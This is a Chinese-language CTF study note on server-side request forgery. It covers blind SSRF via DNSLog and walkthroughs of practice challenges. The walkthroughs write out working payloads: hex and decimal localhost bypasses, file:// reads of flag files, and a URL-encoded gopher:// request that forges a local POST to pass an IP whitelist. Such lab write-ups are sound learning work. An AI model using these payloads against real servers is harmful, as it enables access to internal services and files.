---
title: "系统2：SSRF服务端请求伪造"
tags:
  - ctf
  - web方向
  - 系统学习部分
---

[All labs | Web Security Academy](https://portswigger.net/web-security/all-labs#server-side-request-forgery-ssrf)

[ 漏洞解析--SSRF 从小白到透彻，一篇就够！ - 知乎](https://zhuanlan.zhihu.com/p/1949397300800631532)
# `ssrf`是什么

**服务端请求伪造**，由攻击阵构造请求，由**服务器端**发起请求的安全漏洞。

**形成的原因?** 通常是服务器提供了**从其他服务器获取数据**的窗口,但没有对目标地址进行严格的过滤和限制

例如：
- 允许用户指定url的图片下载功能
- RSS订阅(简易信息聚合),接口回调,在线文档解析等 

### 框架

$$
客户端\xleftrightarrow[12][12]
$$


有两种思路:
### 有回显--直接访问

请求结果被返回到了前端(回显型)

### 无回显外网--DNSLog

没有回显,属于**盲SSRF**.

方法:
1. 使用`dnslog`平台或是自己搭建([dig.pm/](https://link.zhihu.com/?target=https%3A//dig.pm/))
2. 控制url,访问dnslog网址
3. 同时,除了`http`,`https`等协议,还有`gopher`,`dict`,`ftp`等协议可以尝试


## 做题

### 青岑SSRF专题

#### >>EZSSRF_1

用127.0.0.1直接显示ip被阻拦了，尝试绕过：

http://0x7f000001:9001/ --十六进制
http://2130706433:9001/ --十进制

还有：
http://127.1:9001

还是9001，同上

#### >>EZSSRF_2

使用分段式hex绕过

```payload
http://0x7f.0.0.1:9001
```

#### >>EZSSRF_3

本题支持伪协议

```payload
file:///flag.txt
```

#### >>EZSSRF_4

有上传图片的窗口,而且提示了:

```text
**Supported Protocols:**

HTTP, HTTPS, FTP, Gopher, and File protocols are supported for remote image fetching.
```

尝试使用伪协议读取:
```html
file:///var/www/html/flag.php
```
发现存在文件`flag.php`,抓包查看,得到源码
```php
<?php
error_reporting(0);

$client_ip = $_SERVER['REMOTE_ADDR'] ?? '';
$allowed_ips = ['127.0.0.1', 'localhost'];

if (!in_array($client_ip, $allowed_ips)) {
    http_response_code(403);
    echo json_encode(['error' => 'Access denied']);
    exit;
}

class ImageProcessor {
    private $flag = null;
    
    public function __construct() {
        $this->flag = getenv('FLAG');
    }
    
    public function getFlag() {
        return $this->flag;
    }
}

$processor = new ImageProcessor();

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    header('Content-Type: text/plain; charset=utf-8');
    echo file_get_contents(__FILE__);
    exit;
}

$response = ['status' => 'error', 'message' => 'Invalid request'];

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = json_decode(file_get_contents('php://input'), true);
    
    if (isset($data['action'])) {
        switch ($data['action']) {
            case 'get_flag':
                $response = [
                    'status' => 'success',
                    'flag' => $processor->getFlag()
                ];
                break;
                
            default:
                $response = ['error' => 'Unknown action'];
        }
    }
}

header('Content-Type: application/json');
echo json_encode($response, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES);
?>
```
分析:
```php
$client_ip = $_SERVER['REMOTE_ADDR'] ?? '';
$allowed_ips = ['127.0.0.1', 'localhost'];

if (!in_array($client_ip, $allowed_ips)) {
    http_response_code(403);
    echo json_encode(['error' => 'Access denied']);
    exit;
}
```
限制了只能从服务器访问,且是不可伪造的

当我们直接访问`/flag.php`时,返回:
```json
{"error":"Access denied"}
```

关键部分:
```php

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $data = json_decode(file_get_contents('php://input'), true);
    
    if (isset($data['action'])) {
        switch ($data['action']) {
            case 'get_flag':
                $response = [
                    'status' => 'success',
                    'flag' => $processor->getFlag()
                ];
                break;
                
            default:
                $response = ['error' => 'Unknown action'];
        }
    }
}
```

会检测方法:`POST`以及json body中的内容:`{"action":"get_flag"}`

也就是说,我们需要能够从127.0.0.1这个地址post一个json数组,才能使得源码中的`response`能够得到flag的值,并且echo出来

这里允许使用`gopher`协议,`gopher`允许直接发送一个裸TCP.过程如下:

Gopher 没有改 REMOTE_ADDR，而是让连接真的来自 127.0.0.1

整个链条是这样的：

1. 你（外网 IP）向靶场发一个普通请求，参数是 `image_url=gopher://127.0.0.1:80/_...`。
    
2. 靶场服务器收到后，由**它自己**去解析这个 URL 并建立 TCP 连接。发起连接的进程在靶场机器上，所以对端 socket 的源地址就是 `127.0.0.1`。
    
3. `flag.php` 收到请求时，Web 服务器从 TCP 连接里读出的 `REMOTE_ADDR` 就是 `127.0.0.1`——**这是真实的，不是伪造的**。
    
4. 白名单通过。

构造服务端请求:
```text
POST /flag.php HTTP/1.1
Host: 127.0.0.1
Content-Type: application/json
Content-Length: 21
Connection: close

{"action":"get_flag"}
```
然后转换为url：
```text
%50%4f%53%54%20%2f%66%6c%61%67%2e%70%68%70%20%48%54%54%50%2f%31%2e%31%0a%48%6f%73%74%3a%20%31%32%37%2e%30%2e%30%2e%31%0a%43%6f%6e%74%65%6e%74%2d%54%79%70%65%3a%20%61%70%70%6c%69%63%61%74%69%6f%6e%2f%6a%73%6f%6e%0a%43%6f%6e%74%65%6e%74%2d%4c%65%6e%67%74%68%3a%20%32%31%0a%43%6f%6e%6e%65%63%74%69%6f%6e%3a%20%63%6c%6f%73%65%0a%0a%7b%22%61%63%74%69%6f%6e%22%3a%22%67%65%74%5f%66%6c%61%67%22%7d
```
然后通过gopher发送：
```text
gopher://127.0.0.1:80/_%50%4f%53%54%20%2f%66%6c%61%67%2e%70%68%70%20%48%54%54%50%2f%31%2e%31%0a%48%6f%73%74%3a%20%31%32%37%2e%30%2e%30%2e%31%0a%43%6f%6e%74%65%6e%74%2d%54%79%70%65%3a%20%61%70%70%6c%69%63%61%74%69%6f%6e%2f%6a%73%6f%6e%0a%43%6f%6e%74%65%6e%74%2d%4c%65%6e%67%74%68%3a%20%32%31%0a%43%6f%6e%6e%65%63%74%69%6f%6e%3a%20%63%6c%6f%73%65%0a%0a%7b%22%61%63%74%69%6f%6e%22%3a%22%67%65%74%5f%66%6c%61%67%22%7d
```
截取得到：
```text
SFRUUC8xLjEgMjAwIE9LDQpEYXRlOiBUaHUsIDI5IE9jdCAyMDI2IDEyOjQ1OjUxIEdNVA0KU2VydmVyOiBBcGFjaGUvMi40LjY2IChEZWJpYW4pDQpYLVBvd2VyZWQtQnk6IFBIUC84LjIuMzANClgtQ29udGVudC1UeXBlLU9wdGlvbnM6IG5vc25pZmYNClgtRnJhbWUtT3B0aW9uczogU0FNRU9SSUdJTg0KWC1YU1MtUHJvdGVjdGlvbjogMTsgbW9kZT1ibG9jaw0KQ29udGVudC1MZW5ndGg6IDg1DQpDb25uZWN0aW9uOiBjbG9zZQ0KQ29udGVudC1UeXBlOiBhcHBsaWNhdGlvbi9qc29uDQoNCnsKICAgICJzdGF0dXMiOiAic3VjY2VzcyIsCiAgICAiZmxhZyI6ICJmbGFnezE0ZTAyZjljLThiZWItNDdkZS05ODBiLTM3NzQxOTZhZDM3OH0iCn0=
```
解码即得到flag:
```flag
HTTP/1.1 200 OK
Date: Thu, 29 Oct 2026 12:45:51 GMT
Server: Apache/2.4.66 (Debian)
X-Powered-By: PHP/8.2.30
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
X-XSS-Protection: 1; mode=block
Content-Length: 85
Connection: close
Content-Type: application/json

{
    "status": "success",
    "flag": "flag{14e02f9c-8beb-47de-980b-3774196ad378}"
}
```

为什么用80端口?Web 服务器默认监听 **80 端口**（HTTP）。你用 Gopher 构造的是一个 **HTTP 请求**，要发给能理解 HTTP 协议的服务，所以端口必须对准 Web 服务器监听的端口。

>[!important]
>这部分没咋看懂,打算先去补一下**协议基础**
### bp官方教程
